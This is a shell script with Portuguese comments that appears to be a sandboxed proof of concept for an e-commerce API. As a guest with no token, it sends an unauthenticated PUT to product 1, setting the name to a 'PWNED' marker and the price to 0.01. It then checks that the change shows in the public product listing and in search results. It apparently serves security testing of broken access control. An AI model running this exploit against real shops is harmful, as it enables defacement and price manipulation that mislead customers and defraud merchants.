#!/bin/sh
# F02 — Fluxo de conteudo de produto: escrita (E005) -> exibicao (E003 + E002).
# Guest SEM TOKEN atualiza um produto semeado (PUT /api/Products/:id; gate isAuthorized
# do PUT comentado em server.ts:30). O body inteiro vai a product.update (mass-assign de
# name/description/price; models/product.ts sem validadores). O conteudo escrito e entao
# servido a QUALQUER visitante pelos dois caminhos de leitura:
#   - E003: GET /api/Products (listProducts, routes/products.ts:10-12)
#   - E002: GET /rest/products/search?q=... (searchProducts, routes/search.ts:10-21)
# Prova: a cadeia escrita->exibicao e percorrivel de ponta a ponta sem autenticacao
# alguma, permitindo defacement e manipulacao de preco visiveis a todos os usuarios.
#
# exit 0 = fluxo reproduzido (guest escreveu e o conteudo aparece em E003 E em E002)
# exit 3 = ataque chegou mas a defesa resistiu (write barrado ou conteudo nao exibido)
# exit 2 = falha de preparacao
set -u

BASE="${SANDBOX_BASE_URL:?SANDBOX_BASE_URL ausente}"
MARK="PWNED_F02_$$"

# --- Passo de escrita: E005 como guest (sem Authorization, sem cookie) ---
ATK="{\"name\":\"${MARK}\",\"description\":\"flow write-then-display ${MARK}\",\"price\":0.01}"
echo "== E005 (escrita, guest sem auth): PUT ${BASE}/api/Products/1 =="
echo "body: ${ATK}"
WRESP="$(curl -s -m 60 -w '\n%{http_code}' \
  -X PUT -H 'Content-Type: application/json' \
  --data-binary "${ATK}" \
  "${BASE}/api/Products/1")" || { echo "curl write falhou"; exit 2; }
WCODE="$(printf '%s' "${WRESP}" | tail -n1)"
WBODY="$(printf '%s' "${WRESP}" | sed '$d')"
echo "HTTP ${WCODE}"
echo "${WBODY}"
echo

# --- Passo de leitura E003: GET /api/Products (publico) ---
echo "== E003 (exibicao): GET ${BASE}/api/Products =="
LIST="$(curl -s -m 60 "${BASE}/api/Products")" || { echo "curl list falhou"; exit 2; }
LNAME="$(printf '%s' "${LIST}" | jq -r '.data[] | select(.id==1) | .name' 2>/dev/null)"
LPRICE="$(printf '%s' "${LIST}" | jq -r '.data[] | select(.id==1) | .price' 2>/dev/null)"
echo "produto 1 em E003: name=${LNAME} price=${LPRICE}"
echo

# --- Passo de leitura E002: GET /rest/products/search?q=MARK (publico) ---
echo "== E002 (exibicao via busca): GET ${BASE}/rest/products/search?q=${MARK} =="
SEARCH="$(curl -s -m 60 "${BASE}/rest/products/search?q=${MARK}")" || { echo "curl search falhou"; exit 2; }
SNAME="$(printf '%s' "${SEARCH}" | jq -r '.data[] | select(.id==1) | .name' 2>/dev/null)"
echo "resultado da busca: $(printf '%s' "${SEARCH}" | jq -c '.data[] | {id,name,price}' 2>/dev/null)"
echo

# --- Veredito: escrita sem auth propagada aos dois caminhos de exibicao ---
if [ "${WCODE}" = "200" ] && [ "${LNAME}" = "${MARK}" ] && [ "${SNAME}" = "${MARK}" ]; then
  echo "== VULNERAVEL =="
  echo "Guest sem token escreveu o produto 1 (E005) e o conteudo (${MARK}, price=0.01)"
  echo "e servido a todos via E003 (listagem) e E002 (busca). Cadeia escrita->exibicao"
  echo "completa sem autenticacao. ACCESS.md exige admin para a escrita (E005=deny guest)."
  exit 0
fi

echo "== Defesa resistiu =="
echo "write=${WCODE} e003_name=${LNAME} e002_name=${SNAME}"
exit 3
